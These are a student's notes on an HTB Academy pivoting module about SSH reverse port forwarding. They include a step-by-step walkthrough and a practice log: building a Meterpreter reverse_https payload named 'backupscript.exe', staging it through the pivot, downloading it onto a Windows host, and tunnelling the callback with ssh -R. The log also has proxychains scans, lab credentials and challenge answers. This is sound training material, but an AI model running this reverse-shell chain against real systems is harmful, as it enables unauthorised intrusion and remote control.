Remote/Reverse Port Forwarding with SSH (Note 2)
HTB Academy CPTS path, module notes for Ebenezer (Pivoting, Tunneling, and Port Forwarding)
Recap: Three Forwarding Types So Far
Type
Direction
Use
Local forwarding (-L)
Local port → remote service
Reach a service that only the pivot host can see
Dynamic forwarding (-D)
Local SOCKS proxy → any host on remote network
Explore/scan an unknown network via the pivot
Remote/reverse forwarding (-R)
Remote port → local service
Let a host with no route back to you connect back to your listener
The Scenario
• Attack host (10.10.15.5) ↔ SSH ↔ Ubuntu pivot (10.129.15.50 / 172.16.5.129) ↔ Windows A (172.16.5.19, RDP service).
• Windows A has no route back to the attack host — its outbound connections are limited to 172.16.5.0/23.
• So a direct Metasploit listener/reverse shell from the attack host will not connect: Windows A doesn't know how to route traffic to 10.129.x.x.
Why RDP Alone Isn't Enough
Sometimes a remote desktop session isn't sufficient:
• Uploading/downloading files when the RDP clipboard is disabled
• Needing exploits or low-level Windows API access
• Wanting a Meterpreter session for enumeration beyond built-in Windows tools
The fix: use the Ubuntu server (which can reach both the attack host and Windows A) as a pivot host, and set up remote/reverse port forwarding so Windows A's reverse shell can reach back to the attack host through it.
Step-by-Step Walkthrough
1. Create the Windows payload (msfvenom)
msfvenom -p windows/x64/meterpreter/reverse_https lhost=<InternalIPofPivotHost> -f exe -o backupscript.exe LPORT=8080
• lhost is set to the pivot host's internal IP (172.16.5.129), not the attack host's IP — because that's the only address Windows A can actually reach.
• LPORT=8080 is the port the payload will try to call back to, on the pivot host.
2. Start the Metasploit listener on the attack host
use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_https
set lhost 0.0.0.0
set lport 8000
run
3. Transfer the payload to the pivot host
scp backupscript.exe ubuntu@<ipAddressofTarget>:~/
Uses existing SSH credentials to the Ubuntu server.
4. Serve the payload from the pivot host
python3 -m http.server 8123
Run in the same directory as the uploaded payload.
5. Download the payload onto the Windows target
Invoke-WebRequest -Uri "http://172.16.5.129:8123/backupscript.exe" -OutFile "C:\backupscript.exe"
(Could also just be downloaded via a browser.)
6. Set up the SSH remote port forward
ssh -R <InternalIPofPivotHost>:8080:0.0.0.0:8000 ubuntu@<ipAddressofTarget> -vN
• -R tells the Ubuntu server to listen on 172.16.5.129:8080 and forward all incoming connections there to the attack host's 0.0.0.0:8000 (where the Metasploit listener is running).
• -v = verbose, -N = don't open a login shell, just forward.
7. Execute the payload on Windows A
Once run, the payload connects to 172.16.5.129:8080 (the pivot), which SSH forwards back to the attack host's listener on port 8000.
8. Confirm via pivot logs
Verbose SSH debug output on the pivot shows client_request_forwarded_tcpip events: a connection from 172.16.5.19 (Windows A) arriving on port 8080 and being forwarded to 0.0.0.0:8000.
9. Meterpreter session opens
The multi/handler shows a session opening from 127.0.0.1:8000 -> 127.0.0.1 since, from the attack host's perspective, the connection arrives over the local SSH socket, not directly from Windows A. netstat would show the incoming connection as coming from the local SSH service.
Key Takeaways
1. Remote/reverse forwarding (-R) solves the opposite problem from local forwarding: it lets a host with no route back to you reach your listener, by having the pivot host listen on your behalf and forward to you.
2. The payload's lhost/callback target must be the pivot host's IP, never the attack host's IP, since that's all the compromised target can route to.
3. The connection that reaches your Metasploit listener will appear to originate from 127.0.0.1 (localhost) because it arrives through the SSH tunnel, not directly from the target.
4. -R syntax: ssh -R <bind_address_on_pivot>:<remote_port>:<destination_host>:<destination_port> user@pivot.
5. scp + a quick python3 -m http.server on the pivot are a simple, reliable way to stage payloads/tools onto an internal target.
Quick Command Reference
Command
Purpose
msfvenom -p <payload> lhost=<pivot_ip> LPORT=<port> -f exe -o <file>
Build payload pointed at the pivot
use exploit/multi/handler + set lhost/lport + run
Start the matching listener
scp <file> user@host:~/
Copy payload to pivot
python3 -m http.server <port>
Serve payload for download onto target
Invoke-WebRequest -Uri <url> -OutFile <path>
Download payload on Windows target
ssh -R <pivot_ip>:<remote_port>:<dest_host>:<dest_port> user@pivot -vN
Set up the reverse forward
Practice Reminder
Beyond answering the module's challenge questions, practice this technique hands-on: try to actually obtain a reverse shell from the Windows target using the steps above.
My Notes / To Work On
• 

Question 1
Which IP address assigned to the Ubuntu server Pivot host allows communication with the Windows server target? (Format: x.x.x.x)
Answer: 172.16.5.129

Question 2
What IP address is used on the attack host to ensure the handler is listening on all IP addresses assigned to the host? (Format: x.x.x.x)
Answer 0.0.0.0

practising
In addition to answering the challenge questions, practice this technique and try to obtain a reverse shell from the Windows target.
> msfvenom -p windows/x64/meterpreter/reverse_https lhost= 172.16.5.129 -f exe -o backupscript.exe LPORT=8080
>  msfconsole
msf >  use exploit/multi/handler
[*] Using configured payload generic/shell_reverse_tcp
msf exploit(multi/handler) >  set payload windows/x64/meterpreter/reverse_https
 => windows/x64/meterpreter/reverse_https
msf exploit(multi/handler) > set lhost 0.0.0.0
lhost => 0.0.0.0
msf exploit(multi/handler) >  set lport 8000
lport => 8000
msf exploit(multi/handler) > run

> ssh -D 9050 ubuntu@10.129.202.64
> proxychains nmap -v -sn 172.16.5.19
Nmap scan report for 172.16.5.19
Host is up (0.00s latency).
Nmap done: 1 IP address (1 host up) scanned in 0.93 seconds

> proxychains nmap -v -Pn -sT 172.16.5.19 -p 445,135,3389,139
PORT     STATE SERVICE
135/tcp  open  msrpc
139/tcp  open  netbios-ssn
445/tcp  open  microsoft-ds
3389/tcp open  ms-wbt-server
> scp backupscript.exe ubuntu@10.129.202.64:~/
> ssh ubuntu@10.129.202.64
ubuntu@WEB01:~$ python3 -m http.server 8123
>  proxychains4 xfreerdp3 /v:172.16.5.19 /u:victor  /p:'pass@123'
PS C:\Users\victor> Invoke-WebRequest -Uri "http://172.16.5.129:8123/backupscript.exe" -OutFile "C:\Users\victor\backupscript.exe"
> ssh -R 172.16.5.129:8080:0.0.0.0:8000 ubuntu@10.129.202.64 -vN
then click the payload on the windows

